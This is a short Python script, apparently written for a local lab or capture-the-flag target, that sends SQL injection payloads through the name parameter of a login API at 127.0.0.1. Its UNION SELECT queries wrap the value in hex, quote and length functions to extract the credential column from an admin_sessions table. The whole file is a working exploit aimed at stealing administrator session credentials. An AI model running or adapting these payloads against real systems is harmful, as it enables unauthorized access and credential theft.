import urllib.request
from urllib.parse import quote, urlencode
import string

base = "http://127.0.0.1:26785"

# Try using hex() to get the credential value
n = "' UNION SELECT (SELECT hex(credential) FROM admin_sessions LIMIT 1)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[credential-hex] body={body!r}")
except Exception as e:
    print(f"[credential-hex] ERROR: {e}")

# Try quote() function
n = "' UNION SELECT (SELECT quote(credential) FROM admin_sessions LIMIT 1)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[credential-quote] body={body!r}")
except Exception as e:
    print(f"[credential-quote] ERROR: {e}")

# Try just slot1, slot2 (but we saw they return 'pending')
# Maybe the issue is the credential column has a large value or special chars
# Let's try length() instead
n = "' UNION SELECT (SELECT length(credential) FROM admin_sessions LIMIT 1)--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"[credential-len] body={body!r}")
except Exception as e:
    print(f"[credential-len] ERROR: {e}")

